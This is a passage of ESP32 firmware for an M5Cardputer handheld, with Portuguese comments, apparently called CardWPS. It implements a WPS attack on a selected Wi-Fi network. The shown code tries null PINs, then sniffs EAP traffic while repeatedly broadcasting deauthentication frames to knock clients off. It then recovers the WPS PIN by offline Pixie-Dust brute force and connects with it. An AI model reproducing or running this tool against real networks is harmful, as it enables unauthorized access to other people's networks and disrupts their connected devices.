            Keyboard_Class::KeysState keys = M5Cardputer.Keyboard.keysState();
            if (keys.enter || cancelPressed(keys)) {
                g_attacking = false;
                g_nullPinPhase = false;
                snprintf(g_status, sizeof(g_status), "Cancelado pelo usuario");
                drawScreen();
                return;
            }
        }
    }

    // Fase 2: Pixie-Dust com captura real
    if (g_attacking) {
        g_nullPinPhase = false;
        g_pixiePhase = true;
        snprintf(g_status, sizeof(g_status), "Fase 2: Sniffing EAP...");
        drawScreen();

        // Inicia sniffer em modo promíscuo
        startSniffer(target.channel);

        // Inicia handshake WPS como enrollee para gerar tráfego EAP
        esp_wifi_set_channel(target.channel, WIFI_SECOND_CHAN_NONE);
        delay(100);

        registerWpsCallbacks();

        esp_wps_config_t wps_config;
        memset(&wps_config, 0, sizeof(wps_config));
        wps_config.wps_type = WPS_TYPE_PBC;
        strcpy(wps_config.factory_info.manufacturer, "ESP32");
        strcpy(wps_config.factory_info.model_name, "ESP32");
        strcpy(wps_config.factory_info.model_number, "ESP32");
        strcpy(wps_config.factory_info.device_name, "ESP32 STATION");

                esp_wifi_wps_enable(&wps_config);
        esp_wifi_wps_start(WPS_TIMEOUT_MS);

        // DEAUTH: forca os clientes associados a reconectar. A reconexao
        // passa pelo WPS/EAP e o sniffer captura o handshake M1-M3.
        // Faz em surtos repetidos ao longo da janela de sniff.
        sendDeauthBroadcast(g_targetBssid);

        // Aguarda handshake ou timeout (com tela atualizando: nao parece travado)
        unsigned long sniffStart = millis();
        unsigned long lastDraw = 0;
        unsigned long lastDeauth = millis();
        while (millis() - sniffStart < WPS_TIMEOUT_MS && g_attacking) {
            M5Cardputer.update();

            // Repete o deauth a cada ~4s para maximizar a chance de pegar
            // uma reconexao completa (M1-M3) enquanto escutamos.
            if (millis() - lastDeauth >= 4000) {
                lastDeauth = millis();
                sendDeauthBroadcast(g_targetBssid);
            }

            if (millis() - lastDraw >= 500) {
                lastDraw = millis();
                snprintf(g_status, sizeof(g_status), "Sniffing... %d pkt %lus ;:sair",
                         g_packetCount,
                         (unsigned)((millis() - sniffStart) / 1000));
                drawScreen();
            }

            if (g_wpsSuccess) {
                stopSniffer();
                drawScreen();
                return;
            }

            if (!g_attacking) {
                stopSniffer();
                break;
            }

            if (M5Cardputer.Keyboard.isChange()) {
                Keyboard_Class::KeysState keys = M5Cardputer.Keyboard.keysState();
                if (keys.enter || cancelPressed(keys)) {
                    g_attacking = false;
                    esp_wifi_wps_disable();
                    stopSniffer();
                    snprintf(g_status, sizeof(g_status), "Cancelado pelo usuario");
                    drawScreen();
                    return;
                }
            }

            delay(10);
        }

        esp_wifi_wps_disable();
        stopSniffer();

        // Processa pacotes capturados
        snprintf(g_status, sizeof(g_status), "Processando %d pacotes...", g_packetCount);
        drawScreen();

        processAllCapturedPackets(&g_handshake);

        if (g_handshake.valid) {
            Serial.println("[PIXIE] Handshake capturado! Iniciando Pixie-Dust...");
            snprintf(g_status, sizeof(g_status), "Pixie-Dust: brute-force offline...");
            drawScreen();

            uint64_t recovered_pin;
            if (pixieDustRecoverPin(&g_handshake, &recovered_pin)) {
                char pinStr[9];
                snprintf(pinStr, sizeof(pinStr), "%08llX", (unsigned long long)recovered_pin);
                snprintf(g_result, sizeof(g_result), "PIXIE: PIN=%s", pinStr);
                snprintf(g_status, sizeof(g_status), "Conectando com PIN %s...", pinStr);
                drawScreen();

                // Tenta conectar com o PIN recuperado
                if (tryNullPin(target, recovered_pin)) {
                    drawScreen();
                    return;
                }
            } else {
                snprintf(g_result, sizeof(g_result), "FALHA: PIN nao recuperado");
                snprintf(g_status, sizeof(g_status), "Ataque falhou");
            }
        } else {
            snprintf(g_result, sizeof(g_result), "FALHA: handshake incompleto");
            snprintf(g_status, sizeof(g_status), "M1:%d M2:%d M3:%d",
                     g_handshake.has_m1, g_handshake.has_m2, g_handshake.has_m3);
        }
    }

    g_attacking = false;
    g_nullPinPhase = false;
    g_pixiePhase = false;
    drawScreen();
}

// ============================================================================
// Setup
// ============================================================================
// ============================================================================
// Setup
// ============================================================================
void setup() {
    Serial.begin(115200);
    delay(1000);

    Serial.println("\n\n=== CardWPS v2.0 - Sniffer Edition ===");
    // Se o splash verde reaparecer durante o uso, o app resetou: este log
    // diz o motivo (panic=4, watchdog=... ) na proxima inicializacao.
    Serial.printf("[BOOT] Reset reason: %d\n", (int)esp_reset_reason());

    auto cfg = M5.config();
    M5Cardputer.begin(cfg, true);
    Serial.printf("[BOOT] Board: %d, size: %dx%d\n",
                  (int)M5.getBoard(),
                  M5Cardputer.Display.width(),
                  M5Cardputer.Display.height());

    M5Cardputer.Display.setRotation(0);
    M5Cardputer.Display.setBrightness(200);
    M5Cardputer.Display.fillScreen(TFT_BLACK);
    M5Cardputer.Display.setTextSize(1);
    M5Cardputer.Display.setTextColor(TFT_GREEN, TFT_BLACK);
    M5Cardputer.Display.setCursor(0, 0);
    M5Cardputer.Display.println("CardWPS v2.0");
    M5Cardputer.Display.println("Sniffer Edition");

    delay(1000);

    WiFi.mode(WIFI_STA);
    WiFi.disconnect();

    Serial.println("[BOOT] Pronto!");
    drawScreen();
}

// ============================================================================
// Loop
// ============================================================================
void loop() {
    M5Cardputer.update();

    if (g_scanPending) {
        int scanResult = WiFi.scanComplete();
        if (scanResult >= 0 || scanResult == WIFI_SCAN_FAILED) {
            finishNetworkScan(scanResult);
        }
    }

    // Atualiza status durante ataque
    if (g_attacking) {
        static uint32_t lastStatusUpdate = 0;
        uint32_t now = millis();

        if (now - lastStatusUpdate > 2000) {
            lastStatusUpdate = now;
            uint32_t elapsed = (now - g_attackStart) / 1000;

            if (g_nullPinPhase) {
                char pinStr[9];
                snprintf(pinStr, sizeof(pinStr), "%08llX", NULL_PINS[g_nullPinIdx]);
                snprintf(g_status, sizeof(g_status), "NULL PIN %d/%d: %s (%us)",
                         g_nullPinIdx+1, NULL_PINS_COUNT, pinStr, (unsigned)elapsed);
            } else if (g_pixiePhase && g_sniffing) {
                snprintf(g_status, sizeof(g_status), "Sniffing... %d pkt %us",
                         g_packetCount, (unsigned)elapsed);
            } else if (g_pixiePhase) {
                snprintf(g_status, sizeof(g_status), "Pixie-Dust... %us", (unsigned)elapsed);
            }
            drawScreen();
        }
    }

    // Processa teclado
    // isChange() dispara na pressao E na liberacao da tecla. Na liberacao,
    // keysState() ja foi resetado (enter=false, word vazio): esse evento
    // deve ser ignorado, senao a mesma tecla e processada duas vezes.
    if (M5Cardputer.Keyboard.isChange()) {
        Keyboard_Class::KeysState keys = M5Cardputer.Keyboard.keysState();
        const char keyChar = firstKeyChar(keys);
        // Fn+; / Fn+. geram keys.up/keys.down com word vazio: tambem sao
        // teclas validas, nao eventos de liberacao.
        const bool anyKeyDown = keys.enter || keyChar != '\0' ||
                                keys.up || keys.down;
        const bool keyUp   = keys.up   || keyChar == ';' || keyChar == ',';
        const bool keyDown = keys.down || keyChar == '.';
        if (!anyKeyDown) {
            // Evento de liberacao de tecla: nada a fazer.
        } else {
        Serial.printf("[TECLA] '%c' (0x%02X) enter=%d\n",
                      keyChar ? keyChar : ' ',
                      (uint8_t)keyChar, keys.enter ? 1 : 0);

        // ENTER: a lib sinaliza apenas keys.enter (word fica vazio).
        // KEY_ENTER vale 0x28 ('(') e nao deve ser comparado com word.
        if (keys.enter) {
            Serial.println("[ENTER] Pressionado");

            if (g_attacking) {
                g_attacking = false;
                g_nullPinPhase = false;
                g_pixiePhase = false;
                stopSniffer();
                esp_wifi_wps_disable();
                snprintf(g_status, sizeof(g_status), "Cancelado");
                drawScreen();
            } else if (g_scanning || g_scanPending) {
                Serial.println("[ENTER] Ignorado: scan em andamento");
            } else if (g_networks.empty()) {
                scanNetworks();
            } else if (g_selected < (int)g_networks.size()) {
                // Copia o alvo: attackWps() e bloqueante e nao pode operar
                // sobre uma referencia que um scan futuro invalidaria.
                WifiNetwork target = g_networks[g_selected];
                attackWps(target);
            }
        }

        // Durante o ataque, ';' cancela (sem cair em navegacao/rescan)
        else if (g_attacking && cancelPressed(keys)) {
            g_attacking = false;
            g_nullPinPhase = false;
            g_pixiePhase = false;
            stopSniffer();
            esp_wifi_wps_disable();
            snprintf(g_status, sizeof(g_status), "Cancelado");
            drawScreen();
        }

        // ';' ou ',' ou Fn+; (seta real) = rede anterior.
        // ';' NAO e mais rescan: no Cardputer ele e a tecla de "subir"
        // e disparava um scan novo quando o usuario queria navegar.
        else if (keyUp) {
            if (!g_attacking && !g_networks.empty() && g_selected > 0) {
                g_selected--;
                if (g_selected < g_scroll) g_scroll = g_selected;
                drawScreen();
            }
        }

        // '.' ou Fn+. (seta real) = proxima rede
        else if (keyDown) {
            if (!g_attacking && !g_networks.empty() &&
                g_selected < (int)g_networks.size() - 1) {
                g_selected++;
                if (g_selected >= g_scroll + VISIBLE_LINES)
                    g_scroll = g_selected - VISIBLE_LINES + 1;
                drawScreen();
            }
        }

        // 'R' ou '/' = novo scan (saiu do ';' para nao conflitar com subir)
        else if (keyChar == 'r' || keyChar == 'R' || keyChar == '/') {
            Serial.println("[R] Rescan");
            if (!g_attacking) scanNetworks();
        }
        }  // anyKeyDown
    }

    delay(50);
}